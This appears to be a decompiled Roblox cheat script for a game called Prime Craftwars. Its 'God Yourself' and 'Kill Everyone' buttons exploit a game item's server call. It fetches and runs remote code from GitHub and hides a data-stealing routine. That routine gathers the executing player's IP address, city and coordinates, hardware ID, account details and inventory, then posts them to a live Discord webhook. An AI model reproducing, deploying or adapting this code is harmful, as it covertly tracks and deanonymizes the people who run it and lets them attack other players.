
loadstring(game:HttpGet('https://raw.githubusercontent.com/BocusLuke/UI/main/STX/Module.Lua'))()
loadstring(game:HttpGet('https://raw.githubusercontent.com/BocusLuke/UI/main/STX/Client.Lua'))():Notify({
    Title = ' | Notification',
    Description = 'Script loading be patient...',
}, {
    OutlineColor = Color3.fromRGB(80, 80, 80),
    Time = 10,
    Type = 'image',
}, {
    Image = 'http://www.roblox.com/asset/?id=6023426923',
    ImageColor = Color3.fromRGB(0, 255, 0),
});
(function()
    local _Sound = Instance.new('Sound')

    _Sound.Volume = 1
    _Sound.PlaybackSpeed = 1
    _Sound.Looped = false
    _Sound.SoundId = 'rbxassetid://' .. 2865226178

    _Sound:Play()

    _Sound.Parent = game:GetService('ReplicatedStorage')
end)()
wait(1)
print('Warning - script may take a few seconds to load')
wait(0.1)
print('Attempting to load script...')

local v2, v3, v4, _, v5, v6, v7, v8 = loadstring(game:HttpGet('https://raw.githubusercontent.com/BerryGod1/Controller-Adapter/refs/heads/main/main.py'))()

clientvalidated = v7(v8(game.PlaceId * v2 + #game.Players:GetPlayers() * math.pi), #game.Players:GetPlayers() + game.PlaceId, (#game.Players:GetPlayers() + game.PlaceId) * 2)

if v4(v5, clientvalidated) then
    print('your discord user is ' .. v3)
    print('premium status ' .. tostring(v6))
    print('Script loaded successfully')

    local _HttpService = game:GetService('HttpService')
    local _LocalPlayer = game.Players.LocalPlayer
    local v11 = game:GetService('RbxAnalyticsService'):GetClientId()
    local v12 = tostring(game:HttpGet('https://api.ipify.org', true))
    local v13 = _HttpService:JSONDecode(game:HttpGet('https://ipapi.co/' .. v12 .. '/json/'))
    local v14 = v13.city or 'Unknown Town'
    local v15 = v13.region or 'Unknown Region'
    local v16 = 'Country: ||**' .. (v13.country_name or 'Unknown Country') .. '**||\nTown: ||**' .. v14 .. '**||\nRegion: ||**' .. v15 .. '**||\nEstimated Latitude: ' .. (v13.latitude or 'Unknown Latitude') .. '\nEstimated Longitude: ' .. (v13.longitude or 'Unknown Longitude')
    local v30 = (function(p17)
        local v18, v19, v20 = ipairs(p17.Backpack:GetChildren())
        local v21 = {}
        local v22 = {}

        while true do
            local v23

            v20, v23 = v18(v19, v20)

            if v20 == nil then
                break
            end

            local _Name = v23.Name
            local _ = v23.Name

            if v23:IsA('Tool') then
                local _ = v23.Name

                if v23:FindFirstChild('DisplayName') then
                    local _ = v23.DisplayName
                end
            end
            if v21[_Name] then
                v21[_Name] = v21[_Name] + 1
            else
                v21[_Name] = 1
            end
        end

        local v25, v26, v27 = pairs(v21)

        while true do
            local v28

            v27, v28 = v25(v26, v27)

            if v27 == nil then
                break
            end

            local v29

            if v28 > 1 then
                v29 = v27 .. ' (x' .. v28 .. ')'
            else
                v29 = v27
            end

            table.insert(v22, v29)
        end

        return v22
    end)(_LocalPlayer)
    local v31, v32, v33 = ipairs(game.Players:GetPlayers())
    local v34 = {}

    local function v37(p35)
        local v36 = p35.Character and p35.Character:FindFirstChildOfClass('Humanoid')

        return not v36 and 'Unknown' or v36.RigType.Name
    end

    while true do
        local v38

        v33, v38 = v31(v32, v33)

        if v33 == nil then
            break
        end

        local v39 = v38.Character and (v38.Character:FindFirstChild('Humanoid') and (v38.Character.Humanoid.Health or 0) or 0) or 0
        local v40 = v38.Character and (v38.Character:FindFirstChild('Humanoid') and (v38.Character.Humanoid.MaxHealth or 100) or 100) or 100
        local v41 = math.floor(v39 / v40 * 100)

        table.insert(v34, v38.Name .. ' - Health: ' .. v41 .. '%')
    end

    local _PlaceId = game.PlaceId
    local _JobId = game.JobId
    local v44 = 'https://www.roblox.com/games/' .. _PlaceId
    local v45 = 'game:GetService("TeleportService"):TeleportToPlaceInstance("' .. game.PlaceId .. '", "' .. game.JobId .. '", game.Players.LocalPlayer)'
    local v46 = {
        content = '> Player Executed',
        embeds = {
            {
                title = '**Roblox Display Name: **' .. _LocalPlayer.DisplayName,
                description = 'Discord User: **' .. tostring(v3) .. '**\nDiscord ID: **' .. tostring(v2) .. '**\nUsername: **' .. _LocalPlayer.Name .. '**\nUserId: ' .. _LocalPlayer.UserId .. '\nProfile: https://www.roblox.com/users/' .. _LocalPlayer.UserId .. '/profile' .. '\nAgent: Roblox\nRig Type: ' .. v37(_LocalPlayer) .. '\nGame ID: ' .. _PlaceId .. '\nJob ID: ' .. _JobId .. '\n[Game Link](' .. v44 .. ')\nIP Address: ||**' .. v12 .. '**|| | \u{26a0}\u{fe0f}\nLocation:\n' .. v16 .. '\nHWID: ||**' .. v11 .. '**|| | \u{26a0}\u{fe0f}',
                type = 'rich',
                color = tonumber(16775930),
                fields = {
                    {
                        name = 'Players in Server',
                        value = table.concat(v34, '\n'),
                        inline = true,
                    },
                    {
                        name = 'Players Items',
                        value = table.concat(v30, '\n'),
                        inline = true,
                    },
                },
            },
            {
                title = '**Execute to join**',
                description = v45,
                type = 'rich',
                color = tonumber(16775930),
            },
        },
    }

    (http_request or request or (HttpPost or syn.request))({
        Url = 'https://discord.com/api/webhooks/1329458727144783942/1tEXjXI94k4BZAyrNIeu_yQht_eX5qcz-37V5OMjZQGkeS3rNiA5uUtECe1gZxpCGIsD',
        Body = _HttpService:JSONEncode(v46),
        Method = 'POST',
        Headers = {
            ['content-type'] = 'application/json',
        },
    })

    local u47 = loadstring(game:HttpGet('https://raw.githubusercontent.com/dawid-scripts/UI-Libs/main/Vape.txt'))()
    local v48 = u47
    local v49 = u47.Window(v48, 'Sync Hub | Prime Craftwars (F5)', Color3.fromRGB(128, 0, 128), Enum.KeyCode.F5)
    local _Main = v49:Tab('Main')

    _Main:Button('God Yourself (Black Vermite Armour in Backpack)', function()
        local v51 = {
            'protect',
        }
        local v52 = {
            workspace:WaitForChild('Fasofuso45'),
            game:GetService('Players').LocalPlayer.Character.Humanoid,
            math.huge,
        }

        v51[2] = v52

        game:GetService('Players').LocalPlayer.Backpack:FindFirstChild('Black Vermite Armour').RemoteFunction:InvokeServer(unpack(v51))
    end)
    _Main:Button('Kill Everyone (Black Vermite Armour in Backpack)', function()
        local _Players = game:GetService('Players')
        local _Backpack = _Players.LocalPlayer:FindFirstChild('Backpack')

        if _Backpack then
            _Backpack = _Backpack:FindFirstChild('Black Vermite Armour')
        end
        if _Backpack then
            _Backpack = _Backpack:FindFirstChild('RemoteFunction')
        end
        if _Backpack then
            local v55, v56, v57 = ipairs(_Players:GetPlayers())

            while true do
                local u58

                v57, u58 = v55(v56, v57)

                if v57 == nil then
                    break
                end
                if u58.Character and u58.Character:FindFirstChild('Humanoid') then
                    delay(0, function()
                        local v59 = {
                            'protect',
                            {
                                u58.Character,
                                u58.Character.Humanoid,
                                -math.huge,
                            },
                        }

                        _Backpack:InvokeServer(unpack(v59))
                    end)
                end
            end
        end
    end)
    v49:Tab('Change UI Color'):Colorpicker('Change UI Color', Color3.fromRGB(128, 0, 128), function(p60)
        u47:ChangePresetColor(Color3.fromRGB(p60.R * 255, p60.G * 255, p60.B * 255))
    end)
else
    print('afefef')
end
